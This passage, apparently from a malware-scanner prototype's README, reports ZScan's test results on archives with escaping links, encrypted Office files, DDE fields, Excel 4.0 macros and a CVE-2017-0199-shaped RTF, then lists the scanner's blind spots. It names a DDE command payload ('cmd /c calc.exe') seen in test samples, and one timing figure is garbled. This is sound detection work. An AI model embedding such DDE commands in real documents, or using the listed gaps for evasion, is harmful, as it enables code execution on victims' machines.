| 273 tar files from the tests of libarchive, GNU tar, Go, Python, npm's reader, tarlz and others, many of them broken on purpose | 3 are HIGH, as programs do find different files in them; 24 have an INFO |
| Tar files built to keep the reader busy (96 kinds, up to 64 MB) | At most 5 s and 191 MB of memory each, most under 2 s |
| Links in archives: 3,426 small archives of every kind that has them (tar, zip, 7-Zip, RAR, cpio, xar), with links to every odd place, unpacked by up to 14 programs or versions in a closed-off folder | One of the programs wrote a file out of its folder for 26 of them, and ZScan reports all 26 (HIGH). It knows every link that one of them makes, but for two entries without a target, of which Python makes a link to their own folder |
| 18,000 random lists of links and files, unpacked by a program that follows every link, in a closed-off folder | Of 1,521 of them a file ends up outside. ZScan reports each one |
| 2,883 real archives with 93,717 links (packages from Ubuntu, npm, PyPI, RubyGems and crates.io, source code, icon sets, test files), and the 44,929 links on this machine | Nothing reported |
| 11,700 7-Zip files with random damage against 7-Zip 26.02 | Of the 37,988 files that 7-Zip gets out of them, ZScan reads 37,723 the same and more of another 9. The report says of the rest that they are damaged. In eight of those 7-Zip has more that is right, 616 bytes in all |
| Another million 7-Zip files with random damage | None takes ZScan more than 0.24 s, and none stops it |
| 7-Zip files built to keep the reader busy (14 kinds, up to 7 MB) | At most 3.6 s and 286 MB of memory each. The worst, a file of 9 KB, took ZScan 0.52 35 s |
| 11,187 cpio archives put together by hand and at random, with odd headers, damage, and files that share their contents, unpacked by bsdtar 3.7.7 and 3.8.9, 7-Zip 23.01 and 26.02 and GNU cpio 2.15 | ZScan reads all files and links that these programs unpack: 86,211 files with the same contents, 1,424 that a program cuts off, fills up or names in its own way, and 4,071 of only zeros. It leaves out archives behind other data, which only GNU cpio opens |
| Cpio archives built to keep the reader busy (44 kinds, up to 64 MB) | At most 3.4 s and 68 MB of memory each |
| Encrypted Office files that LibreOffice 24.2 wrote (Standard encryption for `.xlsx` and `.docx`, RC4 for `.xls`; with an ASCII password, a non-ASCII one and `VelvetSweatshop`, and a workbook whose structure is protected) and msoffcrypto-tool 6.1 (Agile: AES-256, SHA-512, 100,000 rounds) | ZScan decrypts all of them to exactly what msoffcrypto-tool does (for `.xls`, apart from the FilePass record msoffcrypto-tool blanks out), in under 0.2 s each. The other way round, of 24 files encrypted the way the tests do it, LibreOffice opens those of the 7 kinds it supports (without asking, when the password is `VelvetSweatshop`, as Excel does) and msoffcrypto-tool those of its 10; AES-192 and AES-256 Standard encryption and 40- and 56-bit RC4 are beyond LibreOffice, 32-byte salts and AES-192 Agile encryption beyond msoffcrypto-tool |
| 19 files encrypted with `VelvetSweatshop` (Agile) whose settings are written in unusual ways: a `>` inside a value, settings written twice (before and after the real ones, nested, in another namespace), UTF-16 without a byte order mark, no namespace, junk after the settings or their end tags missing | LibreOffice 24.2 opens 12 of them without asking for a password; ZScan decrypts all 19 to the document that was encrypted |
| Embedded objects: the 49 test documents of the oletools project's `oleobj` tests (Word, Excel and PowerPoint in every old and new format, templates and add-ins, OpenDocument, Unicode file names; 33 carry a packaged file, 13 link to a remote object) | All 33 packaged files come out with the contents and names oletools expects (their real Unicode names, where Office stored them). The 4 documents carrying `calc.exe` or a shortcut are now flagged (ZScan 0.44 found them clean); the other 32 are clean, and the 13 links are flagged as before |
| Embedded objects that LibreOffice 24.2 wrote: a packaged file saved in `.doc`, `.docx`, `.xls`, `.ppt` and `.pptx`, and 12 Math formulas saved as Equation Editor objects in `.doc`, `.xls` and `.ppt` | The packaged file comes out of every one, and all 12 equations are followed cleanly to their end, a 3 x 3 matrix among them. (LibreOffice writes an embellishment record in 3 bytes, where the MTEF specification gives 2; ZScan accepts both) |
| Linked objects: the example in Microsoft's specification (MS-OLEDS 3.2, an object linked to an Excel workbook by file monikers, with a Windows link-tracking block), and a CVE-2017-0199-shaped RTF built from the specification | ZScan reads the example's relative and absolute sources (`..\test.xls`, `E:\oleds\excel\test.xls`) and notes the link as INFO. On the RTF, the oletools project's `rtfobj` agrees: an `OLE2Link` object of class StdOleLink, and the same address. The 104 documents of oletools' test set give exactly the results of ZScan 0.45 (they hold no linked objects), and LibreOffice's objects (20-byte `\x01Ole` streams) are not taken for links |
| Word documents with DDE fields: the 12 Word test documents of the oletools project's `msodde` tests (`.doc` from Office 2003, 2013 (UTF-16, Korean) and 2016, `.docx`, `.docm`, Word 2003 and 2007 XML; 5 without DDE), the RTF specification 1.7 (1,502 fields: hyperlinks, page references and more), and documents LibreOffice 24.2 wrote with page number, time, file name, initials and hyperlink fields, in 5 formats | All 7 with DDE are flagged CRIT, with the command msodde shows; ZScan 0.46 found them all clean. The other 5, the specification and the LibreOffice documents are clean. (0.46 rated the specification suspicious, for the `\objupdate` it explains; 0.47 tells the control word from its text.) Documents built to be slow: 11 MB with 300 chains of 32 `QUOTE` fields around 30,000 characters takes 2 s, and a 1.8 MB one that unpacks to 1.8 GB of spaces inside tags takes 2 s and 260 MB of memory |
| Excel files with DDE commands: the 5 of the oletools project's `msodde` tests (`.xlsx`, `.xlsm`, `.xlsb`, Excel 2003 XML, CSV) and 4 encrypted with Excel's built-in password (also `.xls`). Excel 4.0 macros: the project's 7 samples (`.xls` from Excel 97 and 5.0, `.xlt`, `.xlsm`, `.xltm`, `.xlsb`, SYLK) | All 9 are CRIT, with the command `cmd /c calc.exe`; ZScan 0.48 found the command in none. All 7 macro samples are found, with their `Auto_Open` name; 0.48 missed 2 of them and the name in a third |
| Ordinary Office files: 1,898 from the test sets of Apache POI, gnumeric and four spreadsheet libraries for R, Ruby and Perl (996 spreadsheets, the rest documents, slides, web pages, XML and text) | The same findings as ZScan 0.48, in the same time, with one more INFO: one of POI's workbooks really has a DDE link to a price feed |
| CSV files: 3.9 million random texts full of quotes, separators and formulas, read by ZScan and by a plain reader that goes character by character | ZScan finds all 2.9 million links the plain reader does. It finds 9,285 more, where a separator and a sign stand inside quotes earlier in the line |
| Excel, CSV and XML files built to be slow (127 kinds, 64 MB each: floods of cells, quotes, records, links, tags) | At most 10 s and 410 MB of memory, most under 3 s |
| Misleading names: the 8,443,588 file names in all of Ubuntu 24.04's packages | None is flagged in its package. Taken out of it, 28 are: `test.pdf.js`, of one maths library |
| Misleading names: 161,623 files installed on this machine, 38 of them Windows and 4,219 Linux programs, with their contents | None flagged |
| Zip files built to keep the reader busy (4 kinds, up to 16 MB) | Under 0.5 s each; ZScan 0.49 took 8 to 24 s for smaller ones, and four times as long for twice as many entries |
| 896 real zip files (Office documents and others) and 40,000 small ones with random damage, against the reader of ZScan 0.49 | The same files, but for 18 damaged ones in which a wrong size is now put right |
| Pictures, sound and fonts on the whole machine (6,882 files: 6,596 pictures, 183 fonts, 103 sound files) | All recognised, none hiding anything, in under 3 s of processor time for the lot. With ZScan 0.39, 559 of them had a LOW "Very high file entropy" warning; now none has |
| Test pictures and sounds of the Pillow and mutagen projects (1,160 files in dozens of formats, many deliberately broken or unusual: multi-picture JPEGs, truncated PNGs, odd TIFFs, every MP3 tag version) | All clean, nothing taken for hidden. 882 recognised as media; LOW entropy warnings went from 222 with ZScan 0.39 to 20, all on formats it doesn't recognise yet (Targa, Blizzard textures, FLIC animations, OptimFROG, AC-3) |
| Speed against ZScan 0.40 on 39,498 files (8.7 GB: this machine, the PDF and media test sets, 48 Windows DLLs and programs from the llvmlite, pyarrow and onnxruntime packages) | 2.1 times less processor time (825 s to 385 s), 5.8 times less on the Windows programs. The same findings, verdicts and scores on every file (leaving out 2 the system rewrote between the two runs); 7 entropy figures moved in the third decimal |
| "Very high file entropy" on the whole machine | 1,084 warnings with ZScan 0.39, 245 now: the 559 media files and 280 Linux libraries whose debug information is compressed (Ruby's, separate `.debug` files) no longer get one. The rest are compressed data files (git objects, Java modules, browser resource packs) and 2 libraries made mostly of lookup tables |
| Installer package reader against `bsdtar` | Packages, xar archives (no compression, gzip, bzip2, xz) and cpio archives (odc and newc) made by bsdtar give the same files, and bsdtar reads and verifies the test packages zscan's tests build |

With ZScan 0.7.0, 27 files on that machine were reported as not fully scanned: deliberately
corrupt archives in Go and compression-library test data, archives over the member limit, members
over 64 MiB, and RAR test files that are password-protected or solid RAR 4.

## Limits (it's a prototype)

- Static only, so it is easy to evade with obfuscation, and it cannot see behaviour.
- Password-protected 7-Zip and RAR archives can't be opened, even with the password the message gives; nor
  can zip members compressed with LZMA, Deflate64 or another method besides store, deflate and bzip2, or
  locked with PKWARE's own "strong encryption". See "7-Zip files" for what can't be unpacked there. Inno
  Setup installers, NSIS installers compressed with bzip2, and other installers that pack their files, are
  not unpacked, and neither are Mac disk images (`.dmg`). Files over 64 MiB are skipped, which leaves out
  most large app installers.
- Zip files: an archive behind a Linux or Mac program is not opened (behind a Windows program it is),
  and files marked as password-protected in both places are taken to be, even if they aren't. Which
  damaged documents Word really repairs was not tested: that is what ANY.RUN and SANS report.
- RAR files: see "RAR files" for the kinds that can't be unpacked. In a solid archive a broken file can still
  be what the next one builds on. WinRAR then unpacks that one, and ZScan reports it as not read.
- Tar files: a map of the holes in a file that no program writes is reported, but not read in every way that a
  program may read it. The package managers of other languages have readers of their own (Rust, Ruby, Go), which
  ZScan was not compared with.
- Disk images can hold several lists of files, for Windows and for Linux. libarchive reads one of them, so
  ZScan doesn't see what is only in another. Cabinets: what stands behind a damaged file is not read.
- Misleading names: letters of other alphabets that look like Latin ones are not looked for, and
  neither are icons (a program with the icon of a PDF file).
- Mac signatures: the code is checked against its signature, but not who signed it (no certificate
  chain, revocation or notarisation check). Installer packages show who signed them, unchecked too.
- Mac login items (Background Task Management) are not listed by `--autoruns`.
- Saved email: Outlook data files (`.pst`, `.ost`) are not opened, and a mailbox over 64 MiB is
  skipped like any other big file. In Outlook items, embedded objects other than packaged files (an
  embedded Word document, say) are listed as not scanned. Links are not followed, so a file a
  message only links to is not seen.
- Embedded objects: Equation Editor data is checked only in MTEF version 3, the format the Equation
  Editor itself writes. Word's XML formats (Flat OPC and Word 2003 XML), which carry their objects
  and macros as base64, are not opened.
- Linked objects: what a link would load is not fetched, so it is not checked. Links kept outside an
  object are not read: a PowerPoint 97-2003 file's link records and Word's `LINK` fields.
- DDE: fields in Word documents saved as web pages are not read, nor is what a DDE link would fetch.
  Whether Excel shows the warning before it starts a program was not tested.
- Excel 4.0 macros: `.xls` and `.xlsb` files keep formulas as codes, which are not read yet, so there a
  macro sheet is rated by whether it is hidden and starts by itself, not by what it calls. Workbooks of
  Excel 2 to 4 (without an OLE container) are not read, and neither are web queries (`.iqy`) and the data
  connections of a workbook.
- PDF files: documents that need a password to open (unless the message carrying them gives it),
  or that are encrypted with certificates or a security handler other than the standard one, are
  not decrypted, so their scripts and attached
  files are not scanned; neither is what lies beyond the first 16 MiB that ZScan decrypts of one
  document (256 MiB with the `cryptography` package). Exploits hidden in fonts and images (JBIG2,
  TIFF, U3D) are not looked for, and images are not decoded.
- Encrypted Office documents: Word and PowerPoint 97-2003 files and Excel 5/95 workbooks (XOR
  obfuscation) are recognised but not decrypted, and neither are documents encrypted for a
  certificate, with a cipher other than AES (Office 2007+), with add-on ("extensible") encryption,
  or with Rights Management.
- Pictures, sound and video: exploits in the picture or sound data itself (a malformed image that attacks the program showing it, like the 2023 WebP flaw) are not looked for, and pictures are not decoded, so data hidden in the pixels is not found. Base64 text cut up by the file's own structure (a GIF comment's 255-byte blocks) is missed.
- Android apps: the manifest and the files in the APK are checked, but the app's code is not
  decompiled, and code it downloads or decrypts at run time is out of reach.
- The ML check covers ELF, PDF and APK files only (not Windows programs, scripts or Office files) and
  its accuracy through zscan is not yet measured, see "ML check".
- Heuristics are tuned on one Linux machine and one Windows PC. Expect some noise on other kinds of
  files. Windows support is new; the tests run on Windows in CI.
- Signatures are checked on Windows only, for programs and flagged files, and not inside archives
  (but the members of a signed self-extracting archive count as part of the signed program).
  Revocation is not checked (that would need the network), so a signature made with a stolen
  certificate counts as valid until Windows distrusts that certificate.
- YARA with the community rules is the slow part: roughly 15 files a second per core on system
  binaries (about 50 per core without them).
